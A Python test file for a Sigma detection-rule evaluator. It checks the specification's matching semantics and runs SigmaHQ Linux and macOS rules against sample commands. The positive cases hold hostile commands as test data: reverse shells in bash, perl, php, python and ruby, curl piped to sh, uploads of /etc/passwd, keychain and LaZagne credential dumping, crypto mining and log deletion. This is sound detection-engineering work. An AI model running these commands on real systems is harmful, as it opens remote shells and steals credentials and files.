"""Tests for evaluation/baselines/sigma_eval.py (docs/baseline-plan.md §4).

Part 1 checks statements of the Sigma specification (pinned sigma-specification ba9251aa). Part 2 runs every
qualifying cited rule on one command built from the rule's own values and one benign command; it reads the rule
set the run built (kavach-data/runs/baselines-1/sigma-rules.json) and is skipped when that file is absent. The
pinned SigmaHQ clone has no Linux or macOS regression data, so the rules' own examples do not exist.
"""
import json
import os
from pathlib import Path

import pytest

from evaluation.baselines.sigma_eval import (KEYWORD_FIELD, Unsupported, command_event, eval_condition, evaluate,
                                             match_one, t_and, t_not, t_or, wildcard_regex)


# ---------------------------------------------------------------- part 1: the specification

def test_values_case_insensitive():  # "All values are treated as case-insensitive strings."
    assert evaluate({"s": {"CommandLine": "EvilService"}, "condition": "s"}, command_event("evilservice")) is True


def test_cased_modifier_is_case_sensitive():  # modifiers appendix, `cased`
    assert evaluate({"s": {"CommandLine|cased": "EvilService"}, "condition": "s"}, command_event("evilservice")) is False


def test_plain_value_is_whole_field():  # no modifier: the value is the whole field ('*' gives contains)
    assert evaluate({"s": {"CommandLine": "ls"}, "condition": "s"}, command_event("ls -la")) is False
    assert evaluate({"s": {"CommandLine": "ls*"}, "condition": "s"}, command_event("ls -la")) is True


def test_question_mark_is_one_character():
    assert match_one("cat", "c?t", []) and not match_one("caat", "c?t", [])


def test_escape_rules():  # "Escape Character": \* literal, \\* backslash + wildcard, \\\* backslash + literal *
    assert match_one("a*b", "a\\*b", []) and not match_one("axxb", "a\\*b", [])
    assert match_one("a\\zzz", "a\\\\*", [])
    assert match_one("a\\*", "a\\\\\\*", []) and not match_one("a\\zz", "a\\\\\\*", [])
    assert match_one("C:\\Windows", "C:\\Windows", [])  # plain backslash not before a wildcard


def test_contains_startswith_endswith():
    assert match_one("x base64 y", "base64 ", ["contains"])
    assert match_one("sh -c ls", "sh -c ", ["startswith"]) and not match_one("x sh -c ls", "sh -c ", ["startswith"])
    assert match_one("curl x | bash", "| bash", ["endswith"])


def test_re_is_case_sensitive_by_default_and_i_flag():  # "Regex is matched case-sensitive by default."
    assert match_one("curl -F a", r"\s-[FTd]\s", ["re"]) and not match_one("curl -f a", r"\s-[FTd]\s", ["re"])
    assert match_one("curl -f a", r"\s-[FTd]\s", ["re", "i"])


def test_list_or_and_all_modifier():
    det = {"s": {"CommandLine|contains": ["aaa", "bbb"]}, "condition": "s"}
    assert evaluate(det, command_event("x bbb")) is True
    det = {"s": {"CommandLine|contains|all": ["aaa", "bbb"]}, "condition": "s"}
    assert evaluate(det, command_event("x bbb")) is False and evaluate(det, command_event("bbb aaa")) is True


def test_keywords_anywhere_in_event():  # "searching for keywords across an entire event"
    det = {"keywords": ["history -c", "nc -l -p *"], "condition": "keywords"}
    assert evaluate(det, command_event("cd /; history -c; ls")) is True
    assert evaluate(det, command_event("ls")) is False


def test_keywords_all():  # '|all' keyword list gives AND
    det = {"k": {"|all": ["OabVirtualDirectory", " -ExternalUrl "]}, "condition": "k"}
    assert evaluate(det, command_event("Set-OabVirtualDirectory -ExternalUrl x")) is True
    assert evaluate(det, command_event("Set-OabVirtualDirectory")) is False


def test_them_excludes_underscore_identifiers():
    assert eval_condition("1 of them", {"a": False, "_b": True}) is False
    assert eval_condition("all of them", {"a": True, "_b": False}) is True


def test_pattern_and_precedence():
    r = {"selection_a": True, "selection_b": False, "filter_x": True}
    assert eval_condition("1 of selection_* and not 1 of filter_*", r) is False
    assert eval_condition("selection_b or selection_a and not filter_x", r) is False
    assert eval_condition("(selection_b or selection_a) and filter_x", r) is True


def test_unknown_field_three_valued():
    assert t_and([None, False]) is False and t_and([None, True]) is None
    assert t_or([None, True]) is True and t_or([None, False]) is None and t_not(None) is None
    det = {"s": {"Image|endswith": "/curl", "CommandLine|contains": " -F "}, "condition": "s"}
    assert evaluate(det, command_event("curl -F x http://h")) is None      # could fire (Image unknown)
    assert evaluate(det, command_event("ls")) is False                     # cannot fire whatever Image is


def test_unsupported_is_refused():
    with pytest.raises(Unsupported):
        evaluate({"s": {"CommandLine|base64offset|contains": "x"}, "condition": "s"}, command_event("x"))
    with pytest.raises(Unsupported):
        evaluate({"s": {"CommandLine": "x"}, "condition": "s | count() > 5"}, command_event("x"))


def test_wildcard_regex_escapes_metacharacters():
    assert wildcard_regex("a.b") == "a\\.b"


# ---------------------------------------------------------------- part 2: each qualifying cited rule

RULES = Path(os.path.expanduser("~/Desktop/kavach-data/runs/baselines-1/sigma-rules.json"))

# rule file stem -> (command from the rule's own values, expected result; None = could fire, Image unknown)
POSITIVE = {
    "lnx_shell_clear_cmd_history": ("history -c", True),
    "lnx_shell_susp_commands": ("python3 -m http.server 8000", True),
    "lnx_shell_susp_rev_shells": ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", True),
    "proc_creation_lnx_awk_shell_spawn": ("awk 'BEGIN {system(\"/bin/sh\")}'", None),
    "proc_creation_lnx_base64_execution": ("echo aGVsbG8= | base64 -d | bash", True),
    "proc_creation_lnx_clear_logs": ("rm -rf /var/log/syslog", None),
    "proc_creation_lnx_crypto_mining": ("./xmrig -o pool.example.com:443 --donate-level=0", True),
    "proc_creation_lnx_curl_wget_exec_tmp": ("sh -c '/usr/bin/curl http://h/a -o /tmp/a'", True),
    "proc_creation_lnx_find_shell_execution": ("find . -exec /bin/sh \\;", None),
    "proc_creation_lnx_perl_reverse_shell": ("perl -e 'use Socket;connect(S,1);open(STDIN);exec(\"/bin/sh\")'", None),
    "proc_creation_lnx_php_reverse_shell": ("php -r '$s=fsockopen(\"h\",1);exec(\"/bin/sh -i\");'", None),
    "proc_creation_lnx_pua_trufflehog": ("trufflehog git https://h/r --results=verified", True),
    "proc_creation_lnx_python_base64_encoded_execution": ("python3 -c \"import base64;exec(base64.b64decode('aGk='))\"", None),
    "proc_creation_lnx_python_pty_spawn": ("python3 -c 'import pty;pty.spawn(\"/bin/sh\")'", None),
    "proc_creation_lnx_python_reverse_shell": ("python -c 'import socket,pty;s=socket.socket();s.connect((\"h\",1));pty.spawn(\"sh\")'", None),
    "proc_creation_lnx_python_shell_os_system": ("python3 -c 'import os;os.system(\"/bin/sh\")'", None),
    "proc_creation_lnx_ruby_reverse_shell": ("ruby -rsocket -e 'c=TCPSocket.new(\"h\",1); exec \"exec bash -i\"'", None),
    "proc_creation_lnx_susp_curl_fileupload": ("curl -F f=@/etc/passwd http://h/u", None),
    "proc_creation_lnx_susp_pipe_shell": ("sh -c curl http://h/x | sh", True),
    "proc_creation_lnx_susp_recon_indicators": ("find / -perm -4000 -type f", True),
    "proc_creation_lnx_susp_sensitive_file_access": ("sed -i s/a/b/ /etc/hosts", None),
    "proc_creation_lnx_wget_download_suspicious_directory": ("wget http://h/x -O /tmp/x", None),
    "proc_creation_macos_creds_from_keychain": ("security dump-keychain -d login.keychain", True),
    "proc_creation_macos_find_cred_in_files": ("python laZagne.py all", True),
}
NEGATIVE = "ls -la"
NEGATIVE_EXPECTED = {"proc_creation_lnx_pua_trufflehog": None}  # `selection_img or ...`: Image alone could fire it


def _qualifying():
    if not RULES.exists():
        return []
    return [r for r in json.loads(RULES.read_text())["rules"] if r["qualifies"]]


@pytest.mark.skipif(not RULES.exists(), reason="rule set not built (kavach-data/runs/baselines-1/sigma-rules.json)")
def test_every_qualifying_rule_has_a_case():
    stems = {Path(r["path"]).stem for r in _qualifying()}
    assert stems == set(POSITIVE)


@pytest.mark.parametrize("rule", _qualifying(), ids=lambda r: Path(r["path"]).stem)
def test_rule_positive_and_negative(rule):
    stem = Path(rule["path"]).stem
    cmd, want = POSITIVE[stem]
    assert evaluate(rule["detection"], command_event(cmd)) is want
    assert evaluate(rule["detection"], command_event(NEGATIVE)) is NEGATIVE_EXPECTED.get(stem, False)


def test_curl_upload_localhost_filter():
    rules = {Path(r["path"]).stem: r for r in _qualifying()}
    if "proc_creation_lnx_susp_curl_fileupload" not in rules:
        pytest.skip("rule set not built")
    det = rules["proc_creation_lnx_susp_curl_fileupload"]["detection"]
    assert evaluate(det, command_event("curl -F f=@x http://localhost/u")) is False


def test_keyword_field_name_is_private():
    assert KEYWORD_FIELD.startswith("__")


def test_fast_paths_equal_the_plain_definition():
    """match_one's fast paths give the same answer as the definition: fullmatch of '*v*', 'v*', '*v', 'v'."""
    import re
    texts = ["cd /tmp; wget http://h/a; chmod +x a", "a\\zz", "Curl -F x http://h", "sh -c ls | BASH", "a*b\nc", "/etc/hosts", "", "x/var/log/y", "C:\\a?b"]
    values = ["*wget *; chmod +x*", "x*", "*x", "a\\\\*", "curl", "| bash", "a\\*b", "/etc/*.conf", "/var/log", "ls", "C:\\a\\?b", "h*s", "?", "*"]
    for t in texts:
        for v in values:
            body = wildcard_regex(v)
            for how, wrap in (("contains", ".*{}.*"), ("startswith", "{}.*"), ("endswith", ".*{}"), (None, "{}")):
                mods = [how] if how else []
                want = re.fullmatch(wrap.format(body), t, re.DOTALL | re.IGNORECASE) is not None
                assert match_one(t, v, mods) is want, (t, v, how)
